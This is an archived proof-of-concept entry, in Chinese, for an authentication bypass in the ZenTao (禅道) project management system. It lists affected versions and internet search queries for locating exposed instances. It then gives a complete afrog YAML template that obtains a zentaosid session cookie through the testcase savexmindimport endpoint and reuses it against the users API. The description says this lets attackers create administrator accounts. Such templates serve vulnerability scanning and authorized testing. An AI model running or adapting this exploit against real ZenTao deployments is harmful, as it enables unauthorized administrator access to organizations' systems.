---
title: 'zentao-testcase-savexmindimport-unauth: 禅道项目管理系统存在身份认证绕过漏洞'
cve: ''
severity: 严重
type: ''
vendor: 禅道
product: 禅道项目管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-testcase-savexmindimport-unauth.yaml
biupoc_url: https://poc.biu.life/ti/nCNU59w1U6mz-DhDOlT1S3JslyWixnsBs52pbNRt0WFy05zu4un7yhIHb8GleSO2Ho4uKZz_NpVbISXoMfvCA9sgHCR-ci9V1s9Sh9WgD1YezDtsPHOXijCSd1gxsetbRqz0lzfZD4DvAbmmnE95CMZHDW7kUOab3A
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%E9%A1%B9%E7%9B%AE%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/you-fish/p/18292158
- https://rivers.chaitin.cn/blog/cq94u0p0lnechd244a10
- https://www.secrss.com/articles/65646
- https://www.chaosec.com/?p=1521
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%A6%85%E9%81%93-zentaosid-cookie-%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/565cb671-65b5-46a5-8b6a-45b995595835
- https://cn-sec.com/archives/2721930.html
- https://www.cnblogs.com/0kooo-yz/p/18359939
- https://rustlang.rs/posts/zentao-auth-bypass/
- https://cn-sec.com/archives/2694542.html
---

# zentao-testcase-savexmindimport-unauth: 禅道项目管理系统存在身份认证绕过漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nCNU59w1U6mz-DhDOlT1S3JslyWixnsBs52pbNRt0WFy05zu4un7yhIHb8GleSO2Ho4uKZz_NpVbISXoMfvCA9sgHCR-ci9V1s9Sh9WgD1YezDtsPHOXijCSd1gxsetbRqz0lzfZD4DvAbmmnE95CMZHDW7kUOab3A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **影响产品**：禅道项目管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

禅道项目管理软件是国产的开源免费项目管理软件，禅道系统在开源版、企业版、旗舰版的部分版本中都存在身份认证绕过漏洞，攻击者可利用该漏洞创建管理员用户，获得后台管理员权限。Fofa: app="易软天创-禅道系统"Hunter: app.name="ZenTao 禅道 ALM"Quake: app:"禅道系统"ZoomEye: app:"ZenTaoPMS"

## PoC

```yaml
id: zentao-testcase-savexmindimport-unauth

info:
  name: 禅道项目管理系统存在身份认证绕过漏洞
  author: Y3y1ng
  severity: Critical
  verified: true
  description: |
    禅道项目管理软件是国产的开源免费项目管理软件，禅道系统在开源版、企业版、旗舰版的部分版本中都存在身份认证绕过漏洞，攻击者可利用该漏洞创建管理员用户，获得后台管理员权限。
    Fofa: app="易软天创-禅道系统"
    Hunter: app.name="ZenTao 禅道 ALM"
    Quake: app:"禅道系统"
    ZoomEye: app:"ZenTaoPMS"
  affected: |
    16.x <= 禅道项目管理系统< 18.12（开源版）
    6.x <= 禅道项目管理系统< 8.12（企业版）
    3.x <= 禅道项目管理系统< 4.12（旗舰版）
  reference:
    - https://mp.weixin.qq.com/s/F6EorG4kuNLeD1-BSg_plQ
    - https://mp.weixin.qq.com/s/DIPdon4KR5kpAImtCc95aw
  tags: zentao,chandao,unauth
  created: 2024/05/22

rules:
  r0:
    request:
      method: GET
      path: /zentao/api.php?m=testcase&f=savexmindimport&HTTP_X_REQUESTED_WITH=XMLHttpRequest&productID=dddidkyodsnfamzvjidb&branch=klmnehgxnsmeuhshbooy
    expression: |
      response.status == 200
    output:
      search: '"Set-Cookie: (?P<cookie>zentaosid=[^;]+);".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r1:
    request:
      method: GET
      path: /zentao/api.php/v1/users
      headers:
        Cookie: "{{cookie}};"
    expression: |
      response.status == 400 &&
      response.body.bcontains(b'"error":') &&
      response.body.bcontains(b'company-browse') &&
      response.body.bcontains(b'priv')
  r2:
    request:
      method: GET
      path: /biz/api.php?m=testcase&f=savexmindimport&HTTP_X_REQUESTED_WITH=XMLHttpRequest&productID=dddidkyodsnfamzvjidb&branch=klmnehgxnsmeuhshbooy
    expression: |
      response.status == 200
    output:
      search: '"Set-Cookie: (?P<cookie>zentaosid=[^;]+);".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r3:
    request:
      method: GET
      path: /biz/api.php/v1/users
      headers:
        Cookie: "{{cookie}};"
    expression: |
      response.status == 400 &&
      response.body.bcontains(b'"error":') &&
      response.body.bcontains(b'company-browse') &&
      response.body.bcontains(b'priv')
  r4:
    request:
      method: GET
      path: /max/api.php?m=testcase&f=savexmindimport&HTTP_X_REQUESTED_WITH=XMLHttpRequest&productID=dddidkyodsnfamzvjidb&branch=klmnehgxnsmeuhshbooy
    expression: |
      response.status == 200
    output:
      search: '"Set-Cookie: (?P<cookie>zentaosid=[^;]+);".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r5:
    request:
      method: GET
      path: /max/api.php/v1/users
      headers:
        Cookie: "{{cookie}};"
    expression: |
      response.status == 400 &&
      response.body.bcontains(b'"error":') &&
      response.body.bcontains(b'company-browse') &&
      response.body.bcontains(b'priv')
expression: (r0() && r1()) || (r2() && r3()) || (r4() && r5())
```

独立文件：[`pocs/2025/2025_zentao-testcase-savexmindimport-unauth-禅道项目管理系统存在身份认证绕过漏洞.yaml`](../../pocs/2025/2025_zentao-testcase-savexmindimport-unauth-禅道项目管理系统存在身份认证绕过漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/zentao-testcase-savexmindimport-unauth.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%A6%85%E9%81%93/%E7%A6%85%E9%81%93%E9%A1%B9%E7%9B%AE%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/you-fish/p/18292158
- https://rivers.chaitin.cn/blog/cq94u0p0lnechd244a10
- https://www.secrss.com/articles/65646
- https://www.chaosec.com/?p=1521
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%A6%85%E9%81%93-zentaosid-cookie-%E8%BA%AB%E4%BB%BD%E8%AE%A4%E8%AF%81%E7%BB%95%E8%BF%87%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/vuldb/detail/565cb671-65b5-46a5-8b6a-45b995595835
- https://cn-sec.com/archives/2721930.html
- https://www.cnblogs.com/0kooo-yz/p/18359939
- https://rustlang.rs/posts/zentao-auth-bypass/
- https://cn-sec.com/archives/2694542.html
